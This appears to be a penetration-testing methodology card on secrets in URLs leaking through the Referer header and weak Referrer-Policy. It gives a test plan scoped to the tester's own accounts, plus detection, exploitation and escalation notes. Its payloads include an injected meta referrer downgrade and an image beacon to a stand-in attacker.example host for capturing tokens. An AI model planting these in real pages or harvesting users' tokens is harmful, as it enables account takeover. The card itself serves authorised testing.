# Referer Header & Referrer Policy Leakage

`pentesting-web/referer-header-and-referrer-policy.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/referer-header-and-referrer-policy.md)

> Secrets placed in URL paths or query strings leak cross-origin via the HTTP Referer header, and weak/absent Referrer-Policy (or injectable meta referrer) lets an attacker exfiltrate the referring URL to an external server.

## Fire when you see (fingerprints)
- Sensitive values in URL path or query string: session IDs, API keys, password-reset/email-confirm tokens, OAuth code/state, SSO tokens in GET URLs
- Missing or permissive Referrer-Policy response header (unsafe-url, no-referrer-when-downgrade) or no policy at all
- Pages that embed cross-origin subresources (<img>, <script>, <link>, analytics/telemetry beacons, third-party CDNs) while carrying a tokenized URL
- Outbound/user-controlled links to external origins on a token-bearing page
- HTML/markup injection sink where <meta name="referrer"> can be inserted


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm a secret rides in a URL path/query **and** the page emits cross-origin requests — point at a concrete token-in-URL (reset/confirm/invite token, OAuth `code`/`state`, session id, API key in GET) and the `Referrer-Policy` response-header value (or its absence) · *expect:* sensitive value in URL **and** policy absent or permissive (`unsafe-url`, `no-referrer-when-downgrade`, or none) · *→* pass: P1 · fail: no secret in URL, or policy already `no-referrer`/`strict-origin*`/`same-origin` with no cross-origin sink → not impactful here, stop.
- [P0.2] controlled accounts only — your own account's token/session (account B you own for the ATO rung); proxy on; **your own collaborator origin** as the sink; capture baseline of the token-bearing page + the `Referer` it emits.

**P1 · Surface mapping**
- [P1.1] enumerate token-bearing URLs: password-reset, email-confirm, invite, OAuth redirect (`code`/`state`), SSO, any GET carrying a session id or API key — one line per flow.
- [P1.2] for each, note whether the page embeds cross-origin subresources (`<img>`/`<script>`/`<link>`, analytics/telemetry beacons, third-party CDNs) or renders outbound links to external origins — these are the `Referer` emitters.
- [P1.3] note any HTML/markup-injection sink on a token page where `<meta name="referrer">` could be inserted (feeds P2.3).

**P2 · Detection probes**
- [P2.1] *do:* load a token-bearing URL with proxy on; inspect `Referer` on each cross-origin subresource/link request (Burp history / DevTools Network) · *expect:* full referring URL incl. path+query (the token) sent to a cross-origin host · *→* pass: P3 · fail: stripped to origin/absent → policy effective, next probe.
- [P2.2] *do:* read the `Referrer-Policy` on the token response · *expect:* absent / `unsafe-url` / `no-referrer-when-downgrade` = full URL leaks cross-origin (browser default is `strict-origin-when-cross-origin`) · *→* pass: P3 · fail: `no-referrer`/`same-origin`/`strict-origin*` → leak suppressed, refute.
- [P2.3] *do (only if HTML-injection sink on the token page):* inject `<meta name="referrer" content="unsafe-url">` + an external beacon (use the Payloads block) · *expect:* in a real target browser, subsequent requests carry the full URL · *→* pass: P3 · fail/unpredictable: record per-browser behavior, do not assume the header is overridden.

**P3 · Confirmation**
- [P3.1] *do:* deterministic confirm — place a known **marker** token in the URL, trigger the cross-origin request to **your own collaborator**, diff collaborator log vs baseline · *expect:* the exact marker appears in the `Referer` line at your collaborator = leak is real and attacker-observable · *→* pass: P4. Floor: your own token to your own sink. (Note: the `#fragment` is never sent — fragment-stored secrets don't leak this way.)

**P4 · Exploitation ladder**
- [P4.1] *do:* harvest a real (your-account) secret end-to-end — generate your own reset/invite link, load it, let the page's cross-origin beacon fire, read the token from your collaborator log · *expect:* usable token captured off-path · *→* **one-record proof, STOP.** Floor: your own account's token only.
- [P4.2] *do:* confirm the captured token is still live — use it once against **account B you own** (complete the reset) · *expect:* token accepted = leak is actionable, not expired-on-use · *→* ceiling toward ATO.

**P5 · Escalation & chaining**
- [P5.1] escalate on your own accounts to the demonstrated ceiling: reset/confirm/invite token in `Referer` → **account takeover** (Related: account-takeover via token leak); session id or OAuth `code`/`state` → session hijack / auth-code theft; API key in URL → authenticated API access. Pivot condition: the leaked value replays successfully.
- [P5.2] chain to `html-injection`/`xss`: an injection sink on the token page plants both the `<meta referrer>` downgrade and the exfil beacon — pivot when P2.3 shows the sink reaches page markup. Note CWE-598 (secrets also leak via history/proxy logs/analytics) as supporting impact, not a separate finding.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: baseline (policy header + `Referer` with secret), the cross-origin request carrying the token, the collaborator log line with the marker, before/after of the token replay, raw req/resp, screenshot/HAR (redact any third-party value; use only your own token). Run the 8-gate. Severity = demonstrated ceiling (token→ATO Critical; session/OAuth leak High; policy-missing with no reachable sink or no secret in URL = defense-in-depth only, not a standalone finding).

**P7 · Write-back**
- record confirmed / refuted (policy effective, no cross-origin sink, token expires on first use) / blocked-by-control + evidence ref to this card's `## Live results` and engagement memory; note which flow leaked and the live-token verdict. Refutations are first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a known marker token placed in YOUR OWN token-bearing URL appears verbatim in the `Referer` line received at the operator-controlled cross-origin collector, absent from a baseline where an effective policy strips it — AND one concrete capability is shown once: the leaked token still authenticates / completes the reset against YOUR OWN account B. The `#fragment` is never sent, so fragment-stored secrets do not leak this way (true negative).
- **Success shapes:** `Referrer-Policy` absent / `unsafe-url` / `no-referrer-when-downgrade` (vs browser default `strict-origin-when-cross-origin`) leaking full path+query to a cross-origin emitter (`<img>`/`<script>`/`<link>`, analytics/telemetry beacon, third-party CDN, outbound link); token classes — password-reset / email-confirm / invite, OAuth `code`/`state`, session id, API key in a GET URL; meta-referrer downgrade (`<meta name="referrer" content="unsafe-url">`) only where an HTML-injection sink reaches page markup (verify per-browser — behaviour is unpredictable, not assumed). Policy `no-referrer` / `same-origin` / `strict-origin*` with no cross-origin sink = suppressed (refute).
- **Benign proof (floor):** your own account's token to your own collector only — capture ONE marker in the Referer log, confirm it replays once on your own account B, then STOP; redact any third-party value; never harvest a real user's token.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: reset/confirm/invite token that replays → ATO = Critical; session id or OAuth `code`/`state` → session hijack / auth-code theft = High; API key → authenticated API access = High; policy-missing with no reachable cross-origin sink, or no secret in the URL = Low / defense-in-depth only, not a standalone finding.
- **Fallback:** clean deterministic oracle (marker observed in the collaborator Referer log + one token replay on a controlled account).

**Dedup:** collapse-by-root-cause · key = the shared root cause {secret-in-URL + weak/absent Referrer-Policy} across all token-bearing flows (reset | confirm | invite | OAuth | session | API-key) → one canonical finding + the affected-flow count; one fix (keep secrets out of URLs / set `no-referrer`) closes them (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Load a URL that contains a secret (token, session id) and inspect the Referer header sent on cross-origin subresource and link requests (Burp proxy history / DevTools Network)
- Check for a Referrer-Policy response header and its value; absent or unsafe-url means full URL incl. query is sent cross-origin
- Enumerate token-bearing URLs (password reset, email confirm, invite, OAuth redirect) and confirm whether they embed third-party resources that would receive the Referer
- Where HTML injection exists, inject <meta name="referrer" content="unsafe-url"> and verify in the real target browser whether it weakens the effective policy for subsequent requests (behavior is unpredictable; do not assume)


## Exploitation
- Harvest the referring URL (with its secret token/param) at an attacker-controlled origin via a cross-origin request triggered from the sensitive page
- Use a cross-origin link or auto-loading subresource (image/beacon) to force the browser to emit Referer with the secret
- If HTML injection is present, inject a page-wide <meta name="referrer" content="unsafe-url"> plus an external <img>/beacon to downgrade policy and capture the full referrer


## Escalation
- Leaked password-reset / email-confirmation / invite token in Referer -> account takeover
- Leaked session identifier or OAuth code/state in Referer -> session hijack / auth code theft
- Leaked API key in URL -> authenticated API access


## Bypasses
- meta name=referrer injection to override/weaken a server-set Referrer-Policy for subsequent requests (verify per-browser; dynamically injected or conflicting meta policies behave unpredictably)


## Payloads
```
Referrer-Policy: no-referrer
Referrer-Policy: strict-origin-when-cross-origin
<meta name="referrer" content="unsafe-url">
<img src="https://attacker.example/collect" alt="">
```


## Notes
- Referer can include origin, path and query string but never the URL fragment (#...), so fragment-stored secrets are not leaked via Referer
- strict-origin-when-cross-origin is the modern browser default; no-referrer suppresses the header entirely
- Referrer-Policy is defense-in-depth only: real fix is keep secrets out of URLs (use headers/body over TLS) and fix the underlying HTML injection
- Secrets in URLs also leak via browser history, server/proxy logs, analytics, and copied links - not only Referer (CWE-598)


## Related
- html-injection
- xss
- CWE-598 (GET request with sensitive query strings)
- account-takeover via token leak

